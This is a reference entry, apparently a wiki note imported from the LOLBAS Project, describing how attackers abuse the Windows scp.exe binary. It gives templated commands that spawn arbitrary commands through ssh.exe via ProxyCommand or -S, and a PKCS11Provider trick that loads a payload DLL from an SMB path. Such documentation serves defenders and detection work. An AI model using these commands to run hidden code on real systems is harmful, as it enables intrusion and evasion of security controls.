---
title: "scp.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, execute]
---
# scp.exe

Used for uploading or downloading files over SSH.

## How attackers use it
- **Execute** (T1202): Spawns specified command from `scp.exe` -> `ssh.exe`, even if no SSH server is running on localhost (or any other address specified).
  `scp.exe -o ProxyCommand="{CMD}" . localhost:.`
- **Execute** (T1202): Spawns specified command from `scp.exe` -> `ssh.exe`, even if no SSH server is running on localhost (or any other address specified).
  `scp.exe -S "{CMD}" . localhost:.`
- **Execute** (T1218): Loads a DLL from an absolute path or SMB path into child process `ssh.exe` by abusing the `PKCS11Provider` option. The payload executes upon DLL load (`DllMain`) and requires exporting `C_GetFunctionList` to prevent premature termination by `scp.exe`.
  `scp -o PKCS11Provider="{PATH_SMB:.dll}" . win@github.com:.`

## Normal locations
- `C:\Windows\System32\OpenSSH\scp.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
